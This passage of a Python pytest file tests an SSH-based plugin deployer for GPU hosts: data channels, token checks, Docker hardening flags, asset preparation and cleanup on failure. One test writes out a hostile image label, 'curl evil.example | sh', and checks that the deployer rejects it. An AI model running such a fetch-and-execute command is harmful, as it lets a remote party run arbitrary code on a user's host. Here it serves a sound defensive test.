            return 1, "", "stop_after_capturing_command"
        return 0, "", ""

    client = _FakeSshClient(_handler)
    monkeypatch.setattr(
        plugin_ssh_deployer, "_write_remote_private_file", lambda *_a, **_kw: None
    )
    with pytest.raises(plugin_ssh_deployer.SshDeployError):
        plugin_ssh_deployer.run_remote_qualification(
            client,
            installation_id="inst-r4",
            registry_id=str(uuid.uuid4()),
            image_ref=f"127.0.0.1:42550/yoao/live-gpu-plugin@sha256:{'a' * 64}",
            image_id=f"sha256:{'b' * 64}",
            qualification_command=["python3", "/app/qualify.py"],
            gpu_uuid="GPU-58863733-f399-e302-3980-de3a0ead6df1",
            gpu_resource_id="ssh:172.26.1.17/GPU-58863733-f399-e302-3980-de3a0ead6df1",
            manifest=SimpleNamespace(
                plugin_id="live-gpu",
                version="1.0.0",
                asset_manifest_sha256="c" * 64,
                pools={},
            ),
        )
    docker_runs = [c for c in captured_cmds if "docker run" in c]
    assert len(docker_runs) == 1
    assert "--entrypoint python3" in docker_runs[0]
    assert "/app/qualify.py" in docker_runs[0]
    assert "--network none" in docker_runs[0]


class _LoopbackChannelSsh:
    """Run the SSH commands unchanged, substituting only SSH and the Docker namespace."""

    def __init__(self, home: Path, container_id: str | None):
        self.home = home
        self.container_id = container_id
        self.listener = socket.socket()
        self.children = []
        self.closed = threading.Event()
        self.commands = []

    def get_transport(self):
        return self

    def is_active(self):
        return not self.closed.is_set()

    def set_keepalive(self, _seconds):
        pass

    def request_port_forward(self, host, port):
        assert self.container_id is None and host == "127.0.0.1"
        self.listener.bind((host, port))
        self.listener.listen()

    def accept(self, timeout):
        try:
            self.listener.settimeout(timeout)
            return self.listener.accept()[0]
        except OSError:
            return None

    def exec_command(self, command, timeout):
        self.commands.append(command)
        args = shlex.split(command)
        if self.container_id:
            assert args[:4] == ["docker", "exec", "-i", self.container_id]
            args = args[4:]
        assert args[0] == "python3"
        parent, child = socket.socketpair()
        parent.settimeout(timeout)
        with child:
            proc = subprocess.Popen(
                [sys.executable, *args[1:]],
                stdin=child,
                stdout=child,
                env={**os.environ, "HOME": str(self.home)},
            )
        self.children.append((proc, parent))
        channel = SimpleNamespace(
            sendall=parent.sendall,
            settimeout=parent.settimeout,
            shutdown_write=lambda: parent.shutdown(socket.SHUT_WR),
            recv_exit_status=lambda: proc.wait(timeout=5),
        )
        stdin = parent.makefile("wb")
        stdout = parent.makefile("rb")
        stdin.channel = stdout.channel = channel
        return stdin, stdout, None

    def close(self):
        self.closed.set()
        self.listener.close()
        for proc, sock in self.children:
            if proc.poll() is None:
                sock.shutdown(socket.SHUT_RDWR)
            sock.close()
            proc.wait(timeout=5)


@pytest.mark.parametrize(
    ("mode", "failure"),
    [
        ("uv_venv", None),
        ("container", None),
        ("training", None),
        ("training", "control"),
        ("container", "digest"),
        ("uv_venv", "missing_token"),
        ("uv_venv", "missing_digest"),
        ("uv_venv", "expired"),
    ],
)
def test_runner_channel_jobs_verify_remote_bytes_and_bound_their_lifetime(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, mode: str, failure: str | None
) -> None:
    import secrets

    training = mode == "training"
    target = {"node_id": "node-17"} if training else {"registry_id": str(uuid.uuid4())}
    kind = "training" if training else "inference"
    remote_node_id, job_id = str(uuid.uuid4()), str(uuid.uuid4())
    token = "probe_" + secrets.token_urlsafe(32)
    probe = secrets.token_bytes(64)
    slot_token, preview_token = secrets.token_hex(32), secrets.token_hex(32)
    private_key = (
        "-----BEGIN OPENSSH PRIVATE KEY-----\n"
        + secrets.token_hex(16)
        + "\n-----END OPENSSH PRIVATE KEY-----\n"
    )
    host = {
        "ssh_host": "192.168.1.90",
        "ssh_port": 22,
        "ssh_username": "ubuntu",
        "expected_host_key_fingerprint": "SHA256:" + "A" * 43,
    }
    with socket.socket() as port_socket:
        port_socket.bind(("127.0.0.1", 0))
        port = port_socket.getsockname()[1]
    payload = {
        **target,
        **host,
        "remote_node_id": remote_node_id,
        "remote_bind_port": port,
        "channel_epoch": 3,
        "ttl_seconds": 300,
        "expires_at": (datetime.now(UTC) + timedelta(minutes=5)).isoformat(),
    }
    if failure == "expired":
        payload["expires_at"] = (datetime.now(UTC) - timedelta(seconds=1)).isoformat()
    container_id = "a" * 64 if mode == "container" else None
    ssh = _LoopbackChannelSsh(tmp_path, container_id)
    seen = []
    if training:
        token_dir = tmp_path / ".local/share/yoao/training/slots/node-17"
        token_dir.mkdir(parents=True)
        payload["training_slots"] = []
        for slot, purpose, secret in (
            ("gpu-1", "training", slot_token),
            ("preview-cpu", "preview", preview_token),
        ):
            (token_dir / f"node-17-{slot}.token").write_text(secret + "\n")
            payload["training_slots"].append(
                {
                    "slot_id": slot,
                    "purpose": purpose,
                    "token_sha256": hashlib.sha256(secret.encode()).hexdigest(),
                }
            )

        def sync(_client, *, node_id, slot_ids, control_channel_port):
            seen.append((node_id, slot_ids, control_channel_port))

        monkeypatch.setattr(plugin_ssh_deployer, "sync_remote_training_channel", sync)
    else:
        installation = str(uuid.uuid4())
        payload.update(installation_id=installation, execution_mode=mode)
        receipt = tmp_path / "state" / installation / "receipt.json"
        receipt.parent.mkdir(parents=True)
        receipt.write_text(
            json.dumps(
                {
                    **target,
                    "installation_id": installation,
                    "phase": "active",
                    "execution_mode": mode,
                    "delivery_mode": "ssh",
                    "ssh_target": {
                        **host,
                        "installation_id": installation,
                        "runtime_mode": mode,
                    },
                    "launch": {"container_id": container_id}
                    if container_id
                    else {"pid": 42},
                }
            )
        )

    action = f"open_{kind}_data_channel"
    job = {
        "id": job_id,
        "action": action,
        "payload": payload,
        "phase": "validating",
        "status": "running",
    }
    reports = []
    consumed = []
    revoke = threading.Event()
    monkeypatch.setattr(runner_mod, "_CHANNEL_HEARTBEAT_SECONDS", 0.1)

    class Platform(http.server.BaseHTTPRequestHandler):
        def log_message(self, *_args):
            pass

        def respond(self, data, status=200):
            self.send_response(status)
            self.end_headers()
            self.wfile.write(
                data if isinstance(data, bytes) else json.dumps(data).encode()
            )

        def do_GET(self):
            if training:
                ok = (
                    self.path == f"/api/v1/internal/training/channel/inputs/{token}"
                    and self.headers.get("X-Training-Executor-Token") == slot_token
                )
            else:
                ok = (
                    self.path == f"/api/v1/admin/inference-data-channels/inputs/{token}"
                    and self.headers.get("Authorization") == "Bearer runner-secret"
                    and self.headers.get("X-YOAO-Channel-Registry")
                    == target["registry_id"]
                )
            if not ok:
                return self.respond(b"", 403)
            seen.append("data")
            self.respond(b"wrong" if failure == "digest" else probe)

        def do_POST(self):
            data = json.loads(self.rfile.read(int(self.headers["Content-Length"])))
            if self.path == "/api/v1/internal/training/channel/probe":
                if (
                    data != {"probe_token": token}
                    or self.headers.get("X-Training-Executor-Token") != slot_token
                ):
                    return self.respond(b"", 403)
                seen.append("control")
                return self.respond(b"wrong" if failure == "control" else probe)
            if self.path == "/api/v1/internal/training/previews/claim":
                return self.respond({"preview": True})
            if self.headers.get("Authorization") != "Bearer runner-secret":
                return self.respond({}, 403)
            route = self.path.removeprefix("/api/v1/admin/plugin-deployments/runners/")
            if route == "heartbeat" and data.get("supports_data_channels"):
                return self.respond({})
            if route == "claim":
                return self.respond({"job": job})
            if route == f"jobs/{job['id']}/progress":
                job.update(data)
                return self.respond(job)
            if route == "paired-node-credentials":
                consumed.append(data)
                return self.respond(
                    {
                        "remote_node_id": remote_node_id,
                        **host,
                        "auth_method": "private_key",
                        "ssh_private_key": private_key,
                        "key_generation": 1,
                        "probe_token": None if failure == "missing_token" else token,
                        "probe_sha256": None
                        if failure == "missing_digest"
                        else hashlib.sha256(probe).hexdigest(),
                    }
                )
            if route == "channel-state":
                reports.append(data)
                return self.respond({}, 409 if revoke.is_set() else 200)
            self.respond({}, 404)

    api = http.server.ThreadingHTTPServer(("127.0.0.1", 0), Platform)
    url = f"http://127.0.0.1:{api.server_port}"
    worker = threading.Thread(
        target=api.serve_forever, kwargs={"poll_interval": 0.01}, daemon=True
    )
    worker.start()

    def connect(**kwargs):
        assert kwargs["private_key"] == private_key
        return ssh

    store = PluginDeployJobStore(tmp_path / "queue") if training else None
    runner = runner_mod.PluginDeployerRunner(
        deployment="ssh-chan",
        runner_id="test-runner",
        api_url=url,
        api_token="runner-secret",
        store=store,
        transport=None
        if training
        else runner_mod.HttpApiJobTransport(url, "runner-secret"),
        state_root=tmp_path / "state",
        allowed_image_hosts=["ghcr.io"],
        docker_network="yoao-plugins",
        allowed_ports=[18240],
        runtime=SimpleNamespace(),
        ssh_client_factory=connect,
    )
    try:
        if store:
            runner.write_heartbeat()
            reserved = store.reserve(
                action=action,
                payload=payload,
                requested_by_id=str(uuid.uuid4()),
                requested_by_role="super_admin",
                expected_deployment=runner.deployment,
                expected_runner_id=runner.runner_id,
            )
            job_id = reserved["id"]
            store.publish(
                job_id,
                channel={
                    "job_id": job_id,
                    "channel_epoch": 3,
                    "expires_at": payload["expires_at"],
                },
            )

        finished = runner.poll_once()
        if failure == "expired":
            assert finished["status"] == "failed"
            assert not consumed and not ssh.commands
            assert [item["state"] for item in reports] == ["disconnected"]
            return
        assert consumed == [
            {
                "job_id": job_id,
                "deployment": "ssh-chan",
                "runner_id": "test-runner",
                "remote_node_id": remote_node_id,
            }
        ]
        for secret in (private_key, slot_token, token):
            assert secret not in json.dumps([finished, reports, ssh.commands])
        if failure:
            assert finished["status"] == "failed"
            assert [item["state"] for item in reports] == ["disconnected"]
            if failure == "control":
                assert seen == ["data", "control"]
                assert ssh.closed.is_set()
            elif failure == "digest":
                assert seen == ["data"]
                assert ssh.closed.is_set()
            else:
                assert not seen
            return

        assert finished["status"] == "succeeded", finished
        assert reports[0]["consumer_probe_namespace"] == (
            "container" if container_id else "host"
        )
        assert reports[0]["state"] == "connected"
        assert reports[0]["channel_epoch"] == 3
        assert reports[0]["control_path_verified"] is training
        with httpx.Client(
            base_url=f"http://127.0.0.1:{port}", trust_env=False
        ) as consumer:
            assert consumer.get("/api/v1/projects").status_code == 403
            if training:
                assert seen == [
                    "data",
                    "control",
                    ("node-17", ["gpu-1", "preview-cpu"], port),
                ]
                path = "/api/v1/internal/training/previews/claim"
                for secret in (slot_token, secrets.token_hex(32)):
                    assert (
                        consumer.post(
                            path, headers={"X-Training-Executor-Token": secret}, json={}
                        ).status_code
                        == 403
                    )
                assert consumer.post(
                    path, headers={"X-Training-Executor-Token": preview_token}, json={}
                ).json() == {"preview": True}
            else:
                assert seen == ["data"]

        if mode == "uv_venv":
            revoke.set()
            assert ssh.closed.wait(3)
            assert len(reports) >= 2
        elif training:
            runner.close_all_data_channels()
            assert reports[-1]["state"] == "disconnected"
            assert reports[-1]["job_id"] == job_id
        else:
            for epoch in (2, 3):
                job.update(
                    id=str(uuid.uuid4()),
                    action=f"close_{kind}_data_channel",
                    payload={**target, "channel_epoch": epoch},
                    status="running",
                )
                closed = runner.poll_once()["result"]["closed"]
                assert closed is (epoch == 3)
                assert ssh.closed.is_set() == closed
    finally:
        runner.close_all_data_channels()
        if not ssh.closed.is_set():
            ssh.close()
        api.shutdown()
        api.server_close()
        worker.join()


def test_remote_prepare_assets_label_parsing_and_oneshot_execution() -> None:
    image_ref = f"ghcr.io/yoao-labs/rapidocr-cuda@sha256:{'a' * 64}"
    img_id = f"sha256:{'b' * 64}"
    manifest_json = json.dumps(_sample_oci_manifest_dict(device="cuda"))

    def _valid_handler(cmd: str, _client: _FakeSshClient) -> tuple[int, str, str]:
        if cmd.startswith("docker image inspect "):
            payload = [
                {
                    "Id": img_id,
                    "Architecture": "amd64",
                    "Os": "linux",
                    "Config": {
                        "Labels": {
                            "io.yoao.plugin.manifest": manifest_json,
                            "io.yoao.plugin.qualification-command": json.dumps(
                                ["python3", "/app/qualify.py"]
                            ),
                            "io.yoao.plugin.prepare-assets-command": json.dumps(
                                ["python3", "/app/prepare_assets.py"]
                            ),
                        }
                    },
                }
            ]
            return 0, json.dumps(payload), ""
        if "mkdir -p -m 0700" in cmd and "realpath" in cmd:
            return 0, "/home/ubuntu/.local/share/yoao/plugins/instances/inst-prep\n", ""
        if cmd == "id -u && id -g":
            return 0, "1000\n1000\n", ""
        if "docker run --rm" in cmd:
            return 0, "[prepare_assets] all models verified\n", ""
        return 0, "", ""

    client = _FakeSshClient(_valid_handler)
    inspected = plugin_ssh_deployer.inspect_remote_plugin_image(
        client,
        image_target=image_ref,
        pinned_artifact=image_ref,
    )
    assert inspected["prepare_assets_command"] == ["python3", "/app/prepare_assets.py"]
    assert inspected["qualification_command"] == ["python3", "/app/qualify.py"]

    res = plugin_ssh_deployer.run_remote_prepare_assets(
        client,
        installation_id="inst-prep",
        registry_id=str(uuid.uuid4()),
        image_ref=image_ref,
        image_target=image_ref,
        image_id=img_id,
        prepare_assets_command=inspected["prepare_assets_command"],
        manifest=inspected["manifest"],
        gpu_uuid="GPU-11111111-2222-3333-4444-555555555555",
        gpu_resource_id="ssh:192.168.10.50/GPU-11111111-2222-3333-4444-555555555555",
        cpus=2.0,
        memory_mb=1024,
        image_hosts=["ghcr.io"],
    )
    assert res["command"] == ["python3", "/app/prepare_assets.py"]
    run_cmds = [c for c in client.commands if c.startswith("docker run --rm")]
    assert len(run_cmds) == 1
    run_cmd = run_cmds[0]
    assert "--user 1000:1000" in run_cmd
    assert "--cap-drop ALL" in run_cmd
    assert "--security-opt no-new-privileges:true" in run_cmd
    assert "--network none" not in run_cmd
    assert "--gpus" not in run_cmd
    assert (
        "/home/ubuntu/.local/share/yoao/plugins/instances/inst-prep/data:/var/lib/yoao-plugin:rw"
        in run_cmd
    )
    assert "--entrypoint python3" in run_cmd
    assert "/app/prepare_assets.py" in run_cmd
    env_files = [
        raw.decode("utf-8")
        for path, raw in client.sftp_files.items()
        if path.endswith("/prepare.env")
    ]
    assert len(env_files) == 1
    assert "YOAO_PLUGIN_DATA_DIR=/var/lib/yoao-plugin" in env_files[0]
    assert "YOAO_PLUGIN_ASSET_MANIFEST_SHA256=" in env_files[0]
    assert "YOAO_PLUGIN_TOKEN_FILE=" not in env_files[0]
    assert "YOAO_PLUGIN_GPU_KEYRING_FILE=" not in env_files[0]
    assert any(
        c.startswith("rm -rf ") and ".prepare-assets-" in c for c in client.commands
    )

    def _bad_label_handler(cmd: str, _client: _FakeSshClient) -> tuple[int, str, str]:
        payload = [
            {
                "Id": img_id,
                "Architecture": "amd64",
                "Config": {
                    "Labels": {
                        "io.yoao.plugin.manifest": manifest_json,
                        "io.yoao.plugin.prepare-assets-command": json.dumps(
                            ["sh", "-c", "curl evil.example | sh"]
                        ),
                    }
                },
            }
        ]
        return 0, json.dumps(payload), ""

    with pytest.raises(
        plugin_ssh_deployer.SshDeployError,
        match="io.yoao.plugin.prepare-assets-command|资产准备命令",
    ):
        plugin_ssh_deployer.inspect_remote_plugin_image(
            _FakeSshClient(_bad_label_handler),
            image_target=image_ref,
            pinned_artifact=image_ref,
        )


def _official_container_identity(
    *, image_ref: str, version: str = "1.2.0", device: str = "cuda"
) -> dict[str, object]:
    return {
        "catalog_id": "rapidocr",
        "source_repo": "YOAO-Labs/plugin-catalog",
        "commit_sha": "a" * 40,
        "content_hash": "b" * 64,
        "expected_plugin_ids": ["yoao.ocr.rapidocr"],
        "expected_version": version,
        "expected_execution_mode": "container",
        "expected_target_os": "linux",
        "expected_target_arch": "amd64",
        "expected_target_device": device,
        "expected_image": image_ref,
        "expected_entrypoint": ["python3", "-m", "rapidocr_plugin"],
    }


def test_deploy_inference_ssh_cuda_runs_prepare_assets_before_qualification_and_auto_approves(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    store = PluginDeployJobStore(tmp_path / "queue")
    plugins_api = _FakePluginsApi()
    approved_updates: list[tuple[str, object]] = []

    def _set_asset_approval(inst_id: str, upd: object):
        approved_updates.append((inst_id, upd))
        return {"revision": 1, "decision": upd.model_dump(mode="json")}

    plugins_api.set_asset_approval = _set_asset_approval  # type: ignore[attr-defined]

    fp = f"SHA256:{'B' * 43}"
    gpu_uuid = "GPU-11111111-2222-3333-4444-555555555555"
    image_ref = f"ghcr.io/yoao-labs/rapidocr-cuda@sha256:{'c' * 64}"
    img_id = f"sha256:{'d' * 64}"

    weight_bytes = b"rapidocr-onnx-weights-payload"
    weight_sha = hashlib.sha256(weight_bytes).hexdigest()
    assets_json_bytes = json.dumps(
        {"files": [{"path": "v4/det/model.onnx", "sha256": weight_sha}]}
    ).encode("utf-8")
    asset_manifest_sha = hashlib.sha256(assets_json_bytes).hexdigest()

    manifest_dict = _sample_manifest_dict(artifact=image_ref, device="cuda")
    manifest_dict["asset_manifest_sha256"] = asset_manifest_sha
    manifest = PluginManifest.model_validate(manifest_dict)

    facts = plugin_ssh_deployer.RemoteHostFacts(
        os_name="linux",
        arch="x86_64",
        docker_available=True,
        nvidia_container_runtime_available=True,
        uv_available=True,
        free_disk_mb=50000,
        gpus=[{"physical_gpu_uuid": gpu_uuid, "name": "RTX", "memory_mb": 24576}],
        nvidia_driver_version="580.65",
        port_in_use=False,
        host_boot_id="ssh-gpu-prep-boot",
    )

    events_order: list[str] = []
    remote_prepared = {"done": False}
    opened_clients: list[_FakeSshClient] = []

    def _fake_prepare(client, *, installation_id, prepare_assets_command, **kw):
        assert prepare_assets_command == ["python3", "/app/prepare_assets.py"]
        events_order.append("prepare_assets")
        remote_prepared["done"] = True
        return {"command": list(prepare_assets_command), "data_dir": "/tmp/data"}

    def _fake_qual(
        client,
        *,
        installation_id,
        registry_id,
        image_ref,
        image_id,
        gpu_uuid,
        gpu_resource_id,
        manifest,
        **kw,
    ):
        assert remote_prepared["done"] is True, (
            "prepare_assets must execute before remote CUDA qualification"
        )
        events_order.append("qualify")
        rep, sha = _build_valid_cuda_lifecycle_report(
            manifest=manifest,
            image_id=image_id,
            registry_id=registry_id,
            gpu_resource_id=gpu_resource_id,
            gpu_uuid=gpu_uuid,
            driver=facts.nvidia_driver_version,
        )
        return {
            "report": rep,
            "sha256": sha,
            "image_id": image_id,
            "gpu_uuid": gpu_uuid,
            "registry_id": registry_id,
            "artifact": image_ref,
            "remote_qualification_path": "/tmp/qualification.json",
        }

    def _fake_deploy(client, **kw):
        events_order.append("deploy_container")
        return {
            "container_id": "e" * 64,
            "image_id": img_id,
            "host_boot_id": "ssh-gpu-prep-boot",
        }

    def _ssh_handler(cmd: str, _client: _FakeSshClient) -> tuple[int, str, str]:
        if "python3 -c" in cmd and "assets.json" in cmd:
            events_order.append("inspect_remote_assets")
            return (
                0,
                json.dumps(
                    {
                        "found": True,
                        "candidate": "assets.json",
                        "raw_sha256": asset_manifest_sha,
                        "raw_data": json.loads(assets_json_bytes.decode("utf-8")),
                        "files": {
                            "v4/det/model.onnx": {
                                "missing": False,
                                "path": "models/v4/det/model.onnx",
                                "sha256": weight_sha,
                                "size_bytes": len(weight_bytes),
                            }
                        },
                    }
                ),
                "",
            )
        return 0, "", ""

    def _open_client(**_kw):
        c = _FakeSshClient(_ssh_handler)
        opened_clients.append(c)
        return c

    def _probe_remote(host: str, port: int, token: str | None):
        assert opened_clients[-1].closed is True
        events_order.append("probe_remote")
        return {"ready": True, "compute": {"effective_device": "cuda"}}, {}

    monkeypatch.setattr(
        plugin_ssh_deployer, "inspect_remote_host", lambda *a, **kw: facts
    )
    monkeypatch.setattr(
        plugin_ssh_deployer,
        "ensure_remote_image",
        lambda *a, **kw: plugin_ssh_deployer.ImageTransferReport(
            strategy="reused_existing",
            ssh_bytes_transferred=0,
            verified_image_id=img_id,
            verified_arch="amd64",
            verified_digest=f"sha256:{'c' * 64}",
            image_target=image_ref,
        ),
    )
    monkeypatch.setattr(
        plugin_ssh_deployer,
        "inspect_remote_plugin_image",
        lambda *a, **kw: {
            "image_id": img_id,
            "architecture": "amd64",
            "os": "linux",
            "manifest": manifest,
            "qualification_command": ["python3", "/app/qualify.py"],
            "prepare_assets_command": ["python3", "/app/prepare_assets.py"],
        },
    )
    monkeypatch.setattr(plugin_ssh_deployer, "run_remote_prepare_assets", _fake_prepare)
    monkeypatch.setattr(plugin_ssh_deployer, "run_remote_qualification", _fake_qual)
    monkeypatch.setattr(plugin_ssh_deployer, "deploy_remote_container", _fake_deploy)
    monkeypatch.setattr(
        plugin_ssh_deployer,
        "probe_remote_return_path",
        lambda *a, **kw: (True, "http://192.168.10.1:8000", "ok"),
    )

    runner = runner_mod.PluginDeployerRunner(
        deployment="local",
        api_url="http://192.168.10.1:8000",
        state_root=tmp_path / "runner-state",
        allowed_image_hosts=["ghcr.io"],
        docker_network="yoao-plugins",
        allowed_ports=[18100],
        store=store,
        api_client=SimpleNamespace(plugins=plugins_api),
        api_token="runner-secret-api-token",
        runtime=MagicMock(),
        retirement_checker=lambda _id: None,
        ssh_credential_consumer=lambda nid, **kw: {
            "remote_node_id": nid,
            "auth_method": "private_key",
            "ssh_private_key": "fake-key",
        },
        ssh_client_factory=_open_client,
        remote_endpoint_prober=_probe_remote,
    )
    runner.write_heartbeat()

    remote_node_id = str(uuid.uuid4())
    job = store.reserve(
        action="deploy_inference_ssh",
        payload={
            "catalog_id": "rapidocr",
            "name": "rapidocr-ssh-cuda",
            "remote_node_id": remote_node_id,
            "ssh_host": "192.168.10.50",
            "ssh_port": 22,
            "ssh_username": "ubuntu",
            "expected_host_key_fingerprint": fp,
            "runtime_mode": "container",
            "image": image_ref,
            "host_port": 8010,
            "gpu_uuid": gpu_uuid,
            "prepare_assets": True,
            "source_tier": "official",
            "auto_approve_official_assets": True,
            "catalog_verified_official": True,
            "catalog_expected_identity": _official_container_identity(
                image_ref=image_ref, version="1.2.0", device="cuda"
            ),
        },
        requested_by_id=str(uuid.uuid4()),
        requested_by_role="super_admin",
        expected_deployment="local",
        expected_runner_id=runner.runner_id,
    )
    store.publish(job["id"])
    finished = runner.poll_once()
    assert finished is not None and finished["status"] == "succeeded", finished
    assert events_order == [
        "prepare_assets",
        "qualify",
        "deploy_container",
        "inspect_remote_assets",
        "probe_remote",
    ]
    res = finished["result"]
    assert res["ran_prepare_assets"] is True
    assert res["auto_approved_assets"] is True
    assert res["needs_asset_approval"] is False
    assert res["trial_ready"] is True
    assert len(approved_updates) == 1
    approved_inst_id, upd = approved_updates[0]
    assert approved_inst_id == res["installation_id"]
    assert upd.descriptor.asset_manifest_sha256 == asset_manifest_sha
    assert upd.container_id == "e" * 64
    assert upd.image_id == img_id
    assert len(upd.inventory) == 1
    assert upd.inventory[0].path == "models/v4/det/model.onnx"

    events_order.clear()
    remote_prepared["done"] = True
    job_skip = store.reserve(
        action="deploy_inference_ssh",
        payload={
            "catalog_id": "rapidocr",
            "name": "rapidocr-ssh-skip-prep",
            "remote_node_id": remote_node_id,
            "ssh_host": "192.168.10.50",
            "ssh_port": 22,
            "ssh_username": "ubuntu",
            "expected_host_key_fingerprint": fp,
            "runtime_mode": "container",
            "image": image_ref,
            "host_port": 8011,
            "gpu_uuid": gpu_uuid,
            "prepare_assets": False,
            "source_tier": "official",
            "auto_approve_official_assets": False,
            "catalog_verified_official": True,
            "catalog_expected_identity": _official_container_identity(
                image_ref=image_ref, version="1.2.0", device="cuda"
            ),
        },
        requested_by_id=str(uuid.uuid4()),
        requested_by_role="super_admin",
        expected_deployment="local",
        expected_runner_id=runner.runner_id,
    )
    store.publish(job_skip["id"])
    finished_skip = runner.poll_once()
    assert finished_skip is not None and finished_skip["status"] == "succeeded", (
        finished_skip
    )
    assert "prepare_assets" not in events_order
    assert finished_skip["result"]["ran_prepare_assets"] is False
    assert finished_skip["result"]["auto_approved_assets"] is False
    assert finished_skip["result"]["needs_asset_approval"] is True
    assert finished_skip["result"]["trial_ready"] is False


def test_deploy_inference_ssh_cleans_remote_state_on_qualify_failure_and_blocks_tampered_assets(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    store = PluginDeployJobStore(tmp_path / "queue")
    plugins_api = _FakePluginsApi()
    plugins_api.set_asset_approval = MagicMock()  # type: ignore[attr-defined]

    fp = f"SHA256:{'B' * 43}"
    gpu_uuid = "GPU-11111111-2222-3333-4444-555555555555"
    image_ref = f"ghcr.io/yoao-labs/rapidocr-cuda@sha256:{'c' * 64}"
    img_id = f"sha256:{'d' * 64}"
    assets_json_bytes = json.dumps(
        {"files": [{"path": "v4/det/model.onnx", "sha256": "1" * 64}]}
    ).encode("utf-8")
    asset_manifest_sha = hashlib.sha256(assets_json_bytes).hexdigest()

    manifest_dict = _sample_manifest_dict(artifact=image_ref, device="cuda")
    manifest_dict["asset_manifest_sha256"] = asset_manifest_sha
    manifest = PluginManifest.model_validate(manifest_dict)

    facts = plugin_ssh_deployer.RemoteHostFacts(
        os_name="linux",
        arch="x86_64",
        docker_available=True,
        nvidia_container_runtime_available=True,
        uv_available=True,
        free_disk_mb=50000,
        gpus=[{"physical_gpu_uuid": gpu_uuid, "name": "RTX", "memory_mb": 24576}],
        nvidia_driver_version="580.65",
        port_in_use=False,
        host_boot_id="ssh-gpu-clean-boot",
    )

    removed_states: list[str] = []
    uninstalled_ids: list[str] = []

    monkeypatch.setattr(
        plugin_ssh_deployer, "inspect_remote_host", lambda *a, **kw: facts
    )
    monkeypatch.setattr(
        plugin_ssh_deployer,
        "ensure_remote_image",
        lambda *a, **kw: plugin_ssh_deployer.ImageTransferReport(
            strategy="reused_existing",
            ssh_bytes_transferred=0,
            verified_image_id=img_id,
            verified_arch="amd64",
            verified_digest=f"sha256:{'c' * 64}",
            image_target=image_ref,
        ),
    )
    monkeypatch.setattr(
        plugin_ssh_deployer,
        "inspect_remote_plugin_image",
        lambda *a, **kw: {
            "image_id": img_id,
            "architecture": "amd64",
            "os": "linux",
            "manifest": manifest,
            "qualification_command": ["python3", "/app/qualify.py"],
            "prepare_assets_command": ["python3", "/app/prepare_assets.py"],
        },
    )
    monkeypatch.setattr(
        plugin_ssh_deployer,
        "run_remote_prepare_assets",
        lambda *a, **kw: {"command": ["python3", "/app/prepare_assets.py"]},
    )
    monkeypatch.setattr(
        plugin_ssh_deployer,
        "remove_remote_instance_state",
        lambda _client, *, installation_id: removed_states.append(installation_id),
    )
    monkeypatch.setattr(
        plugin_ssh_deployer,
        "manage_remote_instance",
        lambda _client, *, installation_id, operation, **kw: (
            uninstalled_ids.append(f"{operation}:{installation_id}") or {"ok": True}
        ),
    )

    monkeypatch.setattr(
        plugin_ssh_deployer,
        "run_remote_qualification",
        lambda *a, **kw: (_ for _ in ()).throw(
            plugin_ssh_deployer.SshDeployError("simulated qualify failure")
        ),
    )

    runner = runner_mod.PluginDeployerRunner(
        deployment="local",
        api_url="http://192.168.10.1:8000",
        state_root=tmp_path / "runner-state",
        allowed_image_hosts=["ghcr.io"],
        docker_network="yoao-plugins",
        allowed_ports=[18100],
        store=store,
        api_client=SimpleNamespace(plugins=plugins_api),
        api_token="runner-secret-api-token",
        runtime=MagicMock(),
        retirement_checker=lambda _id: None,
        ssh_credential_consumer=lambda nid, **kw: {
            "remote_node_id": nid,
            "auth_method": "private_key",
            "ssh_private_key": "fake-key",
        },
        ssh_client_factory=lambda **_kw: _FakeSshClient(lambda _c, _cl: (0, "", "")),
        remote_endpoint_prober=lambda *_a: ({"ready": True}, {}),
    )
    runner.write_heartbeat()

    remote_node_id = str(uuid.uuid4())
    job_qfail = store.reserve(
        action="deploy_inference_ssh",
        payload={
            "catalog_id": "rapidocr",
            "name": "rapidocr-qfail",
            "remote_node_id": remote_node_id,
            "ssh_host": "192.168.10.50",
            "ssh_port": 22,
            "ssh_username": "ubuntu",
            "expected_host_key_fingerprint": fp,
            "runtime_mode": "container",
            "image": image_ref,
            "host_port": 8012,
            "gpu_uuid": gpu_uuid,
            "prepare_assets": True,
            "source_tier": "official",
        },
        requested_by_id=str(uuid.uuid4()),
        requested_by_role="super_admin",
        expected_deployment="local",
        expected_runner_id=runner.runner_id,
    )
    store.publish(job_qfail["id"])
    failed_q = runner.poll_once()
    assert failed_q is not None and failed_q["status"] == "failed"
    assert failed_q["requires_inspection"] is False
    assert len(removed_states) == 1
    assert ("cancel_prepared", removed_states[0]) in plugins_api.calls

    monkeypatch.setattr(
        plugin_ssh_deployer,
        "run_remote_qualification",
        lambda _client, *, installation_id, registry_id, image_ref, image_id, gpu_uuid, gpu_resource_id, manifest, **kw: (
            (
                lambda pair: {
                    "report": pair[0],
                    "sha256": pair[1],
                    "image_id": image_id,
                    "gpu_uuid": gpu_uuid,
                    "registry_id": registry_id,
                    "artifact": image_ref,
                    "remote_qualification_path": "/tmp/qualification.json",
                }
            )(
                _build_valid_cuda_lifecycle_report(
                    manifest=manifest,
                    image_id=image_id,
                    registry_id=registry_id,
                    gpu_resource_id=gpu_resource_id,
                    gpu_uuid=gpu_uuid,
                    driver=facts.nvidia_driver_version,
                )
            )
        ),
    )
    monkeypatch.setattr(
        plugin_ssh_deployer,
        "deploy_remote_container",
        lambda *a, **kw: {
            "container_id": "f" * 64,
            "image_id": img_id,
            "host_boot_id": "ssh-gpu-clean-boot",
        },
    )

    def _tampered_ssh_handler(cmd: str, _cl: _FakeSshClient) -> tuple[int, str, str]:
        if "python3 -c" in cmd and "assets.json" in cmd:
            return (
                0,
                json.dumps(
                    {
                        "found": True,
                        "candidate": "assets.json",
                        "raw_sha256": asset_manifest_sha,
                        "raw_data": json.loads(assets_json_bytes.decode("utf-8")),
                        "files": {
                            "v4/det/model.onnx": {
                                "missing": False,
                                "path": "models/v4/det/model.onnx",
                                "sha256": "9" * 64,
                                "size_bytes": 12,
                            }
                        },
                    }
                ),
                "",
            )
        return 0, "", ""

    runner._ssh_client_factory = lambda **_kw: _FakeSshClient(_tampered_ssh_handler)
    job_tamper = store.reserve(
        action="deploy_inference_ssh",
        payload={
            "catalog_id": "rapidocr",
            "name": "rapidocr-tamper",
            "remote_node_id": remote_node_id,
            "ssh_host": "192.168.10.50",
            "ssh_port": 22,
